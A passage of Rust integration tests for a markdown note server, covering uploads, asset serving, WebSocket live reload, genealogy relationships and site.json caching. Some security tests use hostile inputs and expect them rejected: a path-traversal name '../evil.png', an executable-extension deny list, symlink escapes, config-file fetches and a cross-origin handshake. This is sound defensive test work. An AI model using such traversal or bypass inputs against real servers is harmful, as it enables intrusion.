    let repo = TestRepo::new();
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let first = upload_post(&server, "notes", "pic.png", b"one".to_vec()).await;
    assert_eq!(first.status(), 200);
    let first_json: serde_json::Value = first.json().await.unwrap();
    assert_eq!(first_json["url"], "/notes/pic.png");

    // A second upload of the same name keeps the name and suffixes `-1`.
    let second = upload_post(&server, "notes", "pic.png", b"two".to_vec()).await;
    assert_eq!(second.status(), 200);
    let second_json: serde_json::Value = second.json().await.unwrap();
    assert_eq!(second_json["url"], "/notes/pic-1.png");
    assert_eq!(second_json["name"], "pic-1.png");
    assert_eq!(second_json["path"], "notes/pic-1.png");

    // Both files exist with their own bytes.
    assert_eq!(
        std::fs::read(repo.path().join("notes/pic.png")).unwrap(),
        b"one"
    );
    assert_eq!(
        std::fs::read(repo.path().join("notes/pic-1.png")).unwrap(),
        b"two"
    );
}

#[tokio::test]
async fn test_upload_root_dir() {
    let repo = TestRepo::new();
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    // Empty dir → root-level note; url has no folder segment.
    let resp = upload_post(&server, "", "pic.png", b"root".to_vec()).await;
    assert_eq!(resp.status(), 200);
    let json: serde_json::Value = resp.json().await.unwrap();
    assert_eq!(json["url"], "/pic.png");
    assert_eq!(json["path"], "pic.png");
    assert_eq!(json["name"], "pic.png");
    assert_eq!(std::fs::read(repo.path().join("pic.png")).unwrap(), b"root");
}

#[tokio::test]
async fn test_upload_auth_rejected() {
    let repo = TestRepo::new();

    // Editing disabled → 403 even with the CSRF header.
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    let disabled = server
        .client
        .post(server.url(&upload_url("", "pic.png")))
        .header("X-MBR-Edit", "1")
        .body(b"x".to_vec())
        .send()
        .await
        .unwrap();
    assert_eq!(disabled.status(), 403);
    assert!(!repo.path().join("pic.png").exists());

    // Editing enabled but missing the CSRF header → 403.
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;
    let no_csrf = server
        .client
        .post(server.url(&upload_url("", "pic.png")))
        .body(b"x".to_vec())
        .send()
        .await
        .unwrap();
    assert_eq!(no_csrf.status(), 403);
    assert!(!repo.path().join("pic.png").exists());
}

#[tokio::test]
async fn test_upload_traversal_rejected() {
    let repo = TestRepo::new();
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    // `dir=..` escapes the root → 400, nothing written outside.
    let dir_esc = upload_post(&server, "..", "pic.png", b"x".to_vec()).await;
    assert_eq!(dir_esc.status(), 400);
    assert!(!repo.path().parent().unwrap().join("pic.png").exists());

    // A name containing a separator / `..` → 400 (not a pure basename).
    let name_esc = upload_post(&server, "notes", "../evil.png", b"x".to_vec()).await;
    assert_eq!(name_esc.status(), 400);
    assert!(!repo.path().parent().unwrap().join("evil.png").exists());
}

#[tokio::test]
async fn test_upload_markdown_extension_rejected() {
    let repo = TestRepo::new();
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    // Markdown files must go through /.mbr/create, not /.mbr/upload.
    let resp = upload_post(&server, "notes", "foo.md", b"# not allowed".to_vec()).await;
    assert_eq!(resp.status(), 400);
    assert!(!repo.path().join("notes/foo.md").exists());
}

#[tokio::test]
async fn test_upload_body_limit_rejects_oversize() {
    let repo = TestRepo::new();
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.edit_enabled = true;
        config.upload_max_bytes = 1024; // 1 KiB cap for the test
    })
    .await;
    server.wait_for_scan().await;

    // A 2 KiB body exceeds the 1 KiB cap → 413 (from DefaultBodyLimit).
    let big = vec![0u8; 2048];
    let resp = upload_post(&server, "", "big.bin", big).await;
    assert_eq!(resp.status(), 413);
    assert!(!repo.path().join("big.bin").exists());
}

#[tokio::test]
async fn test_upload_into_template_folder_rejected() {
    let repo = TestRepo::new();
    std::fs::create_dir_all(repo.path().join(".mbr/components")).unwrap();
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    // Even with an allowed media extension, `.mbr/` is off limits: the watcher
    // hot-reloads templates and components from there into every page.
    for (dir, name) in [
        (".mbr", "pic.png"),
        (".mbr/components", "logo.png"),
        ("./.mbr", "pic.png"),
    ] {
        let resp = upload_post(&server, dir, name, b"x".to_vec()).await;
        assert!(
            resp.status().is_client_error(),
            "upload into {dir} must be rejected, got {}",
            resp.status()
        );
    }
    assert!(!repo.path().join(".mbr/pic.png").exists());
    assert!(!repo.path().join(".mbr/components/logo.png").exists());
}

#[tokio::test]
async fn test_upload_executable_extensions_rejected() {
    let repo = TestRepo::new();
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    // The asset uploader must never create a file that the template engine
    // executes or the browser runs as script/style.
    for name in [
        "index.html",
        "mbr-components.min.js",
        "theme.css",
        "config.toml",
        "evil.svg",
    ] {
        let resp = upload_post(&server, "notes", name, b"x".to_vec()).await;
        assert_eq!(
            resp.status(),
            400,
            "upload of {name} must be rejected with 400"
        );
        assert!(!repo.path().join("notes").join(name).exists());
    }

    // Real media still uploads (no regression to the editor's image picker).
    let ok = upload_post(&server, "notes", "pic.png", b"png-bytes".to_vec()).await;
    assert_eq!(ok.status(), 200);
    assert_eq!(
        std::fs::read(repo.path().join("notes/pic.png")).unwrap(),
        b"png-bytes"
    );
}

// ==================== /.mbr asset allowlist ====================

#[tokio::test]
async fn test_mbr_config_toml_is_not_served() {
    let repo = TestRepo::new();
    repo.create_markdown("note.md", "# Note");
    // A real repo config: this file holds the Argon2 edit_token_hash.
    std::fs::write(
        repo.path().join(".mbr/config.toml"),
        "edit_enabled = true\nedit_token_hash = \"$argon2id$v=19$m=19456,t=2,p=1$c2FsdA$aGFzaA\"\n",
    )
    .unwrap();
    std::fs::write(repo.path().join(".mbr/theme.css"), "body { color: red; }").unwrap();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let leaked = server.get("/.mbr/config.toml").await;
    assert_eq!(leaked.status(), 404, "config.toml must never be served");

    // Non-asset files under .mbr/ are equally invisible.
    std::fs::write(repo.path().join(".mbr/.env"), "SECRET=1").unwrap();
    assert_eq!(server.get("/.mbr/.env").await.status(), 404);

    // ...while real assets still come from the repo's .mbr/ folder.
    let css = server.get("/.mbr/theme.css").await;
    assert_eq!(css.status(), 200, "theme.css must still be served");
    assert_eq!(css.text().await.unwrap(), "body { color: red; }");
    assert_eq!(server.get("/.mbr/pico.min.css").await.status(), 200);
    assert_eq!(
        server
            .get("/.mbr/components/mbr-components.min.js")
            .await
            .status(),
        200
    );
}

// ==================== Symlink containment ====================

#[cfg(unix)]
#[tokio::test]
async fn test_symlink_escaping_repo_root_is_not_served() {
    let outside = tempfile::TempDir::new().unwrap();
    let secret = outside.path().join("secret.txt");
    std::fs::write(&secret, "top secret").unwrap();

    let repo = TestRepo::new();
    repo.create_markdown("note.md", "# Note");
    // A symlink whose target lives outside the repository root.
    std::os::unix::fs::symlink(&secret, repo.path().join("secret.txt")).unwrap();
    // ...and one reachable through a directory listing request.
    std::os::unix::fs::symlink(outside.path(), repo.path().join("outside")).unwrap();

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let resp = server.get("/secret.txt").await;
    assert_eq!(
        resp.status(),
        404,
        "a symlink pointing outside the repo must not be served"
    );
    let body = resp.text().await.unwrap_or_default();
    assert!(
        !body.contains("top secret"),
        "file contents outside the repo leaked: {body}"
    );
    assert_eq!(
        server.get("/outside/secret.txt").await.status(),
        404,
        "a symlinked directory outside the repo must not be served"
    );
}

// ==================== Live-reload WebSocket handshake ====================

/// Performs a raw WebSocket handshake and returns the HTTP status line.
///
/// Done over a bare TCP socket because the handshake response is what we are
/// asserting on (101 vs 403), and no WebSocket client crate is available.
async fn ws_handshake_status_line(port: u16, origin: Option<&str>) -> String {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let mut stream = tokio::net::TcpStream::connect(("127.0.0.1", port))
        .await
        .expect("connect failed");
    let origin_header = origin
        .map(|o| format!("Origin: {o}\r\n"))
        .unwrap_or_default();
    let request = format!(
        "GET /.mbr/ws/changes HTTP/1.1\r\n\
         Host: 127.0.0.1:{port}\r\n\
         Upgrade: websocket\r\n\
         Connection: Upgrade\r\n\
         Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n\
         Sec-WebSocket-Version: 13\r\n\
         {origin_header}\r\n"
    );
    stream
        .write_all(request.as_bytes())
        .await
        .expect("write failed");

    let mut buf = [0u8; 256];
    let n = tokio::time::timeout(Duration::from_secs(5), stream.read(&mut buf))
        .await
        .expect("handshake timed out")
        .expect("read failed");
    String::from_utf8_lossy(&buf[..n])
        .lines()
        .next()
        .unwrap_or_default()
        .to_string()
}

#[tokio::test]
async fn test_websocket_upgrade_requires_same_origin() {
    let repo = TestRepo::new();
    repo.create_markdown("note.md", "# Note");
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // Same-origin handshake succeeds.
    let same_origin = format!("http://127.0.0.1:{}", server.port);
    let ok = ws_handshake_status_line(server.port, Some(&same_origin)).await;
    assert!(
        ok.contains("101"),
        "same-origin WebSocket upgrade should succeed, got: {ok}"
    );

    // A page on any other origin must not be able to watch the file feed.
    let cross = ws_handshake_status_line(server.port, Some("http://evil.example.com")).await;
    assert!(
        cross.contains("403"),
        "cross-origin WebSocket upgrade must be 403, got: {cross}"
    );

    // Browsers always send Origin on a WS upgrade; a missing one is rejected.
    let no_origin = ws_handshake_status_line(server.port, None).await;
    assert!(
        no_origin.contains("403"),
        "WebSocket upgrade without Origin must be 403, got: {no_origin}"
    );
}

/// A live-reload socket opened as a page does (`?source=`, same origin), with
/// the handshake consumed. Frames are read with [`ws_next_text`].
#[cfg(feature = "watcher")]
async fn ws_open_live_reload(port: u16, query: &str) -> (tokio::net::TcpStream, Vec<u8>) {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let mut stream = tokio::net::TcpStream::connect(("127.0.0.1", port))
        .await
        .expect("connect failed");
    let request = format!(
        "GET /.mbr/ws/changes{query} HTTP/1.1\r\n\
         Host: 127.0.0.1:{port}\r\n\
         Upgrade: websocket\r\n\
         Connection: Upgrade\r\n\
         Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n\
         Sec-WebSocket-Version: 13\r\n\
         Origin: http://127.0.0.1:{port}\r\n\r\n"
    );
    stream
        .write_all(request.as_bytes())
        .await
        .expect("write failed");
    let mut buf = Vec::new();
    while !buf.windows(4).any(|w| w == b"\r\n\r\n") {
        let mut chunk = [0u8; 512];
        let n = tokio::time::timeout(Duration::from_secs(5), stream.read(&mut chunk))
            .await
            .expect("handshake timed out")
            .expect("read failed");
        assert!(n > 0, "connection closed during the handshake");
        buf.extend_from_slice(&chunk[..n]);
    }
    let end = buf.windows(4).position(|w| w == b"\r\n\r\n").unwrap() + 4;
    let head = String::from_utf8_lossy(&buf[..end]).to_string();
    assert!(head.starts_with("HTTP/1.1 101"), "handshake failed: {head}");
    (stream, buf.split_off(end))
}

/// The next server text frame (servers never mask; mbr's frames are small).
#[cfg(feature = "watcher")]
async fn ws_next_text(stream: &mut tokio::net::TcpStream, buf: &mut Vec<u8>) -> String {
    use tokio::io::AsyncReadExt;

    loop {
        if buf.len() >= 2 {
            let (len, header) = match buf[1] & 0x7f {
                126 if buf.len() >= 4 => (usize::from(u16::from_be_bytes([buf[2], buf[3]])), 4),
                126 => (usize::MAX, 0),
                n => (usize::from(n), 2),
            };
            if header > 0 && buf.len() >= header + len {
                let frame: Vec<u8> = buf.drain(..header + len).collect();
                if frame[0] & 0x0f == 0x1 {
                    return String::from_utf8(frame[header..].to_vec()).expect("utf-8 frame");
                }
                continue;
            }
        }
        let mut chunk = [0u8; 4096];
        let n = tokio::time::timeout(Duration::from_secs(10), stream.read(&mut chunk))
            .await
            .expect("no frame within 10 s")
            .expect("read failed");
        assert!(n > 0, "socket closed");
        buf.extend_from_slice(&chunk[..n]);
    }
}

/// Regression for "a save reloads the page twice": one save is reported many
/// times (FSEvents: created + modified x3, late echoes of a rename), and the
/// page used to reload for each event that reached it — including an echo
/// arriving on the freshly reloaded page. Every frame about the page's own note
/// now carries the fingerprint of what is on disk, exactly the
/// `markdown_source_hash` the reloaded page renders, so `<mbr-live-reload>`
/// reloads only on a real difference. Frames about other files carry none.
#[cfg(feature = "watcher")]
#[tokio::test]
async fn test_live_reload_frames_carry_the_page_fingerprint_for_its_own_note() {
    let repo = TestRepo::new();
    let note = repo.create_markdown("note.md", "# Note\n\none\n");
    let other = repo.create_markdown("other.md", "# Other\n");
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    // The watcher starts on a background thread; give it time to listen.
    tokio::time::sleep(Duration::from_millis(750)).await;

    let (mut ws, mut buf) = ws_open_live_reload(server.port, "?source=note.md").await;
    assert_eq!(
        ws_next_text(&mut ws, &mut buf).await,
        r#"{"status":"connected"}"#
    );

    let edited = "# Note\n\ntwo\n";
    let write_both = || {
        std::fs::write(&note, edited).expect("rewrite note");
        std::fs::write(&other, "# Other\n\nchanged\n").expect("rewrite other");
    };
    write_both();

    let mut own_hashes = Vec::new();
    let mut saw_other = false;
    let deadline = tokio::time::Instant::now() + Duration::from_secs(30);
    while own_hashes.is_empty() || !saw_other {
        assert!(
            tokio::time::Instant::now() < deadline,
            "no frames for both files"
        );
        // Under a loaded test run the watcher may not be listening yet when the
        // first write lands, so the save is never reported. Rewriting the same
        // bytes until both files are seen keeps every note frame's hash equal
        // to `edited`'s. A cancelled wait loses nothing: bytes already read
        // stay in `buf`.
        let Ok(text) =
            tokio::time::timeout(Duration::from_millis(500), ws_next_text(&mut ws, &mut buf)).await
        else {
            write_both();
            continue;
        };
        let frame: serde_json::Value = serde_json::from_str(&text).expect("JSON frame");
        assert!(
            frame.get("path").is_none(),
            "absolute path on the wire: {frame}"
        );
        match frame["relative_path"].as_str() {
            Some("note.md") if frame["event"] != "deleted" => own_hashes.push(
                frame["content_hash"]
                    .as_str()
                    .expect("own note hashed")
                    .to_owned(),
            ),
            Some("other.md") => {
                assert!(frame.get("content_hash").is_none(), "{frame}");
                saw_other = true;
            }
            _ => {}
        }
    }

    let page = server.get_text("/note/").await;
    let rendered = page_source_hash(&page);
    assert_eq!(rendered, mbr::edit_auth::content_hash(edited.as_bytes()));
    assert!(
        own_hashes.iter().all(|hash| *hash == rendered),
        "every frame for the saved note must match the page it reloads to: {own_hashes:?} vs {rendered}"
    );
}

/// The next frame naming `relative_path` (`/`-separated) on a live-reload socket, rewriting
/// the file with `rewrite` every 500 ms until one arrives (under a loaded test
/// run the watcher may not be listening yet when the first write lands).
#[cfg(feature = "watcher")]
async fn ws_frame_for(
    ws: &mut tokio::net::TcpStream,
    buf: &mut Vec<u8>,
    relative_path: &str,
    rewrite: impl Fn(),
) -> serde_json::Value {
    let deadline = tokio::time::Instant::now() + Duration::from_secs(30);
    loop {
        assert!(
            tokio::time::Instant::now() < deadline,
            "no frame for {relative_path}"
        );
        let Ok(text) =
            tokio::time::timeout(Duration::from_millis(500), ws_next_text(ws, buf)).await
        else {
            rewrite();
            continue;
        };
        let frame: serde_json::Value = serde_json::from_str(&text).expect("JSON frame");
        // The watcher reports Windows paths with `\`; the client (and
        // `live_reload::normalized`) compare them `/`-separated, so match the same way.
        let path = frame["relative_path"]
            .as_str()
            .map(|path| path.replace('\\', "/"));
        if path.as_deref() == Some(relative_path) && frame["event"] != "deleted" {
            return frame;
        }
    }
}

/// The Ledgeline Invoicer's layout: invoices name a template under
/// `invoices/tpl/`, root-relative. That folder is watched (neither
/// `ignore_dirs` nor `watcher_ignore_dirs` names it), and saving the template
/// reloads the pages rendered through it — a `template: true` frame — and no
/// other page; the reloaded page shows the edit.
#[cfg(feature = "watcher")]
#[tokio::test]
async fn test_saving_a_page_template_reloads_the_notes_that_use_it() {
    let defaults = mbr::Config::default();
    for dir in ["invoices", "tpl"] {
        assert!(!defaults.ignore_dirs.iter().any(|d| d == dir), "{dir}");
        assert!(
            !defaults.watcher_ignore_dirs.iter().any(|d| d == dir),
            "{dir}"
        );
    }

    let repo = TestRepo::new();
    repo.create_markdown(
        "invoices/2026-001.md",
        "---\ntitle: Invoice 1\ntemplate: /invoices/tpl/invoice.html\n---\nBody\n",
    );
    repo.create_markdown("notes/plain.md", "# Plain\n");
    let template = repo.create_static_file("invoices/tpl/invoice.html", b"<h1>v1 {{ title }}</h1>");
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    assert_html_contains(
        &server.get_text("/invoices/2026-001/").await,
        "<h1>v1 Invoice 1</h1>",
    );
    // The watcher starts on a background thread; give it time to listen.
    tokio::time::sleep(Duration::from_millis(750)).await;

    let (mut invoice_ws, mut invoice_buf) =
        ws_open_live_reload(server.port, "?source=invoices/2026-001.md").await;
    let (mut plain_ws, mut plain_buf) =
        ws_open_live_reload(server.port, "?source=notes/plain.md").await;
    for (ws, buf) in [
        (&mut invoice_ws, &mut invoice_buf),
        (&mut plain_ws, &mut plain_buf),
    ] {
        assert_eq!(ws_next_text(ws, buf).await, r#"{"status":"connected"}"#);
    }

    let save = || std::fs::write(&template, "<h1>v2 {{ title }}</h1>").expect("save template");
    save();
    let frame = ws_frame_for(
        &mut invoice_ws,
        &mut invoice_buf,
        "invoices/tpl/invoice.html",
        save,
    )
    .await;
    assert_eq!(frame["template"], true, "{frame}");
    let other = ws_frame_for(
        &mut plain_ws,
        &mut plain_buf,
        "invoices/tpl/invoice.html",
        save,
    )
    .await;
    assert!(other.get("template").is_none(), "{other}");

    assert_html_contains(
        &server.get_text("/invoices/2026-001/").await,
        "<h1>v2 Invoice 1</h1>",
    );
}

// ============================================================================
// Typed relationships (genealogy fixture)
// ============================================================================

/// Absolute path to the committed genealogy fixture.
fn genealogy_fixture_path() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/genealogy")
}

/// Fetch and parse a JSON endpoint.
async fn get_json(server: &TestServer, path: &str) -> serde_json::Value {
    let text = server.get_text(path).await;
    serde_json::from_str(&text).unwrap_or_else(|e| panic!("invalid JSON from {path}: {e}\n{text}"))
}

#[tokio::test]
async fn test_relationships_in_links_json() {
    let server = TestServer::start_at_path(genealogy_fixture_path()).await;
    server.wait_for_scan().await;

    // John declares parent (George/Martha), spouse (Mary), sibling (Robert),
    // and children (Alice/Sam).
    let john = get_json(&server, "/people/john/links.json").await;
    let rels = john["relationships"]
        .as_array()
        .expect("relationships array");

    // Reciprocal parent edge resolves to George under predicate "parent".
    let george = rels
        .iter()
        .find(|r| r["neighbor"] == "/people/george/")
        .expect("john should have an edge to george");
    assert_eq!(george["predicate"], "parent");
    assert_eq!(george["resolved"], true);

    // Spouse edge to Mary carries the marriage attributes.
    let mary = rels
        .iter()
        .find(|r| r["neighbor"] == "/people/mary/")
        .expect("john should have an edge to mary");
    assert_eq!(mary["predicate"], "spouse");
    assert_eq!(mary["attributes"]["married"], "1948-06-01");
    assert_eq!(mary["attributes"]["place"], "Denver, CO");

    // Children appear under predicate "child".
    assert!(
        rels.iter()
            .any(|r| r["neighbor"] == "/people/alice/" && r["predicate"] == "child"),
        "john should list Alice as a child"
    );
}

#[tokio::test]
async fn test_derived_relationships_on_counterpart() {
    let server = TestServer::start_at_path(genealogy_fixture_path()).await;
    server.wait_for_scan().await;

    // Sam declares NO relationships, but should still see derived parents
    // (John, Mary) and a derived sibling (Alice).
    let sam = get_json(&server, "/people/sam/links.json").await;
    let rels = sam["relationships"]
        .as_array()
        .expect("relationships array");

    let parents: Vec<&str> = rels
        .iter()
        .filter(|r| r["predicate"] == "parent")
        .map(|r| r["neighbor"].as_str().unwrap_or(""))
        .collect();
    assert!(
        parents.contains(&"/people/john/"),
        "Sam's parents: {parents:?}"
    );
    assert!(
        parents.contains(&"/people/mary/"),
        "Sam's parents: {parents:?}"
    );

    assert!(
        rels.iter()
            .any(|r| r["predicate"] == "sibling" && r["neighbor"] == "/people/alice/"),
        "Sam should have derived sibling Alice"
    );

    // All of Sam's edges are derived (declared on other notes).
    assert!(rels.iter().all(|r| r["derived"] == true));
}

#[tokio::test]
async fn test_unresolved_relationship_endpoint_kept_raw() {
    let server = TestServer::start_at_path(genealogy_fixture_path()).await;
    server.wait_for_scan().await;

    // Robert has a spouse edge to an unknown "[[Jane Ghost]]".
    let robert = get_json(&server, "/people/robert/links.json").await;
    let rels = robert["relationships"]
        .as_array()
        .expect("relationships array");
    let ghost = rels
        .iter()
        .find(|r| r["neighbor_raw"] == "[[Jane Ghost]]")
        .expect("unresolved edge should be present");
    assert_eq!(ghost["resolved"], false);
    assert_eq!(ghost["neighbor"], "");
    assert_eq!(ghost["neighbor_title"], "Jane Ghost");
}

#[tokio::test]
async fn test_site_json_relationship_types_and_edges() {
    let server = TestServer::start_at_path(genealogy_fixture_path()).await;
    server.wait_for_scan().await;

    let site = get_json(&server, "/.mbr/site.json").await;

    // relationship_types registry is exposed with concrete labels.
    let types = site["relationship_types"]
        .as_array()
        .expect("relationship_types array");
    let child = types
        .iter()
        .find(|t| t["name"] == "child")
        .expect("child type");
    assert_eq!(child["label_plural"], "Children");
    assert_eq!(child["inverse"], "parent");

    // Per-note resolved relationships are attached to markdown_files entries.
    let files = site["markdown_files"].as_array().expect("markdown_files");
    let george = files
        .iter()
        .find(|f| f["url_path"] == "/people/george/")
        .expect("george entry");
    // In site.json, markdown_files entries carry frontmatter nested (the flat
    // `type` field is a directory-listing convenience, not a site.json field).
    assert_eq!(george["frontmatter"]["type"], "person");
    let george_rels = george["relationships"].as_array().expect("george rels");
    assert!(
        george_rels
            .iter()
            .any(|r| r["predicate"] == "child" && r["neighbor"] == "/people/john/"),
        "George should list John as a child in site.json"
    );
}

#[tokio::test]
async fn test_no_relationship_tracking_disables() {
    let server = TestServer::start_at_path_with(genealogy_fixture_path(), |c| {
        c.relationship_tracking = false;
    })
    .await;
    server.wait_for_scan().await;

    // links.json still serves, but with no relationships array.
    let john = get_json(&server, "/people/john/links.json").await;
    assert!(
        john.get("relationships").is_none()
            || john["relationships"].as_array().map(|a| a.is_empty()) == Some(true),
        "relationships must be absent/empty when tracking is disabled: {john}"
    );

    // site.json omits relationship_types entirely.
    let site = get_json(&server, "/.mbr/site.json").await;
    assert!(site.get("relationship_types").is_none());
}

/// The sidebar mini graph fans out many links.json requests at once. A burst
/// of uncached lookups must all succeed: the inbound grep is single-flighted
/// per page and bounded by a semaphore, so no request stampedes or hangs.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn test_links_json_concurrent_burst_all_succeed() {
    let server = TestServer::start_at_path(genealogy_fixture_path()).await;
    server.wait_for_scan().await;

    // Every person page (distinct inbound greps) plus repeats of the same
    // pages (same-page single-flight) in one concurrent volley.
    let people = [
        "john", "mary", "george", "martha", "alice", "robert", "sam", // distinct
        "john", "mary", "george", // repeats exercise the single-flight path
    ];
    let handles: Vec<_> = people
        .iter()
        .map(|person| {
            let client = server.client.clone();
            let url = server.url(&format!("/people/{person}/links.json"));
            tokio::spawn(async move {
                let response = client.get(&url).send().await.expect("request failed");
                assert_eq!(response.status(), 200, "burst request failed for {url}");
                let text = response.text().await.expect("body read failed");
                let json: serde_json::Value = serde_json::from_str(&text)
                    .unwrap_or_else(|e| panic!("invalid JSON from {url}: {e}\n{text}"));
                assert!(json.is_object(), "expected a JSON object from {url}");
            })
        })
        .collect();

    for handle in handles {
        handle.await.expect("burst task panicked");
    }
}

#[tokio::test]
async fn test_person_page_renders_genealogy_element() {
    let server = TestServer::start_at_path(genealogy_fixture_path()).await;

    // Person pages get the d3 genealogy chart element, not the removed
    // mermaid relationships element.
    let html = server.get_text("/people/john/").await;
    assert_html_contains(&html, "<mbr-genealogy");
    assert_html_not_contains(&html, "<mbr-relationships");
}

#[tokio::test]
async fn test_typed_nonperson_page_has_no_graph_element() {
    // Typed non-person notes lost the inline graph entirely: the sidebar mini
    // graph and the textual Relationships section cover them.
    let repo = TestRepo::new();
    repo.create_markdown(
        "gandalf.md",
        "---\ntype: character\ntitle: Gandalf\n---\n\n# Gandalf\n\nA wizard.\n",
    );

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/gandalf/").await;
    assert_html_not_contains(&html, "<mbr-genealogy");
    assert_html_not_contains(&html, "<mbr-relationships");
}

#[tokio::test]
async fn test_person_page_prefetches_genealogy_chunk() {
    let server = TestServer::start_at_path(genealogy_fixture_path()).await;

    // Person pages idle-prefetch the genealogy chunk so the chart opens fast.
    let html = server.get_text("/people/john/").await;
    assert_html_contains(&html, r#"rel="prefetch""#);
    assert_html_contains(&html, "components/mbr-genealogy.min.js");

    // Non-person pages (the fixture index has no `type`) must not reference
    // the chunk at all.
    let html = server.get_text("/").await;
    assert_html_not_contains(&html, "components/mbr-genealogy.min.js");
}

// ============================================================================
// Body wikilink global resolution (Obsidian-style: current folder first, else
// first match anywhere)
// ============================================================================

#[tokio::test]
async fn test_body_wikilink_resolves_globally_across_folders() {
    let repo = TestRepo::new();
    // Target file lives in one folder...
    repo.create_markdown("Walsh/Patrick Walsh.md", "# Patrick Walsh\n\nBio.");
    // ...and the referencing page is in a *different* folder. `[[Patrick Walsh]]`
    // is not a sibling, so it must resolve to the file's absolute URL. The
    // missing wikilink must stay unresolved (404).
    repo.create_markdown(
        "Notes/family.md",
        "# Family\n\nSee [[Patrick Walsh]] and [[Totally Missing]].",
    );

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // The rendered page links to the target's absolute URL (space percent-
    // encoded by the HTML href escaper).
    let html = server.get_text("/Notes/family/").await;
    assert!(
        html.contains("/Walsh/Patrick%20Walsh/") || html.contains("/Walsh/Patrick Walsh/"),
        "expected a global link to the Patrick Walsh page, got:\n{html}"
    );

    // The globally-resolved target actually serves.
    assert_eq!(
        server.get("/Walsh/Patrick%20Walsh/").await.status(),
        200,
        "globally-resolved wikilink target should serve 200"
    );

    // The genuinely-missing wikilink still 404s (nothing matches anywhere).
    assert_eq!(
        server.get("/Notes/Totally%20Missing/").await.status(),
        404,
        "missing wikilink target must still 404"
    );

    // errors.json: NO broken link for the resolved wikilink, but the missing
    // one IS reported broken.
    let json: serde_json::Value = server
        .get("/Notes/family/errors.json")
        .await
        .json()
        .await
        .unwrap();
    let errors = json["errors"].as_array().unwrap();
    assert!(
        !errors.iter().any(|e| e["type"] == "broken_internal_link"
            && e["target"].as_str().unwrap_or("").contains("Patrick")),
        "resolved [[Patrick Walsh]] must NOT be reported broken: {errors:?}"
    );
    // `target` is the href as emitted into the HTML, so the space arrives
    // percent-encoded (the same convention `broken_media_reference` uses for
    // `src`). Accept either spelling so the assertion is about the *link*, not
    // about escaping.
    assert!(
        errors.iter().any(|e| {
            e["type"] == "broken_internal_link" && {
                let target = e["target"].as_str().unwrap_or("");
                target.contains("Totally Missing") || target.contains("Totally%20Missing")
            }
        }),
        "unresolved [[Totally Missing]] must be reported broken: {errors:?}"
    );
}

// ============================================================================
// Cached site.json + memoized directory listings
// ============================================================================

/// The site.json body is cached, so consecutive requests must return the exact
/// same bytes (and still carry the whole markdown index).
#[tokio::test]
async fn test_site_json_body_is_byte_stable_across_requests() {
    let repo = TestRepo::new();
    repo.create_markdown("alpha.md", "---\ntitle: Alpha\n---\n\nA");
    repo.create_markdown("docs/beta.md", "---\ntitle: Beta\n---\n\nB");
    repo.create_static_file("images/photo.jpg", b"fake jpg data");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let first = server.get_text("/.mbr/site.json").await;
    let second = server.get_text("/.mbr/site.json").await;
    assert_eq!(
        first, second,
        "consecutive site.json responses must be identical"
    );

    let parsed: serde_json::Value = serde_json::from_str(&first).expect("site.json is valid JSON");
    assert!(
        parsed["other_files"].is_null(),
        "site.json must not carry the media catalog"
    );
    let files = parsed["markdown_files"]
        .as_array()
        .expect("markdown_files array");
    assert_eq!(files.len(), 2, "both markdown files must be indexed");
    assert!(parsed["sort"].is_array(), "sort config must be present");
    assert_eq!(parsed["sidebar_style"], "panel");

    // Payload shape: exactly the keys the frontend consumes, no media catalog.
    let mut keys: Vec<&str> = parsed
        .as_object()
        .expect("site.json is an object")
        .keys()
        .map(String::as_str)
        .collect();
    keys.sort_unstable();
    assert_eq!(
        keys,
        vec![
            "index_file",
            "markdown_files",
            "relationship_types",
            "sidebar_max_items",
            "sidebar_style",
            "sort",
        ]
    );
    // Relationship data is injected per entry.
    assert!(files.iter().all(|f| f["relationships"].is_array()));
}

/// Creating a file must invalidate the cached site.json body — a stale cache
/// would hide the new page from every navigation component until restart.
#[tokio::test]
async fn test_site_json_cache_invalidated_when_file_created() {
    let repo = TestRepo::new();
    repo.create_markdown("alpha.md", "---\ntitle: Alpha\n---\n\nA");
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let before: serde_json::Value = serde_json::from_str(&server.get_text("/.mbr/site.json").await)
        .expect("site.json is valid JSON");
    assert_eq!(before["markdown_files"].as_array().unwrap().len(), 1);

    let resp = edit_post(
        &server,
        "/.mbr/create/gamma.md",
        serde_json::json!({ "content": "---\ntitle: Gamma\n---\n\nG" }),
    )
    .await;
    assert_eq!(resp.status(), 200);

    let after: serde_json::Value = serde_json::from_str(&server.get_text("/.mbr/site.json").await)
        .expect("site.json is valid JSON");
    let urls: Vec<&str> = after["markdown_files"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|f| f["url_path"].as_str())
        .collect();
    assert!(
        urls.contains(&"/gamma/"),
        "site.json must include the newly created page: {urls:?}"
    );
}

/// An edit made outside the server (an external editor, `git pull`) must also
/// drop the cached site.json body, via the watcher's debounced invalidation.
// Needs events from disk, which only the `watcher` feature produces.
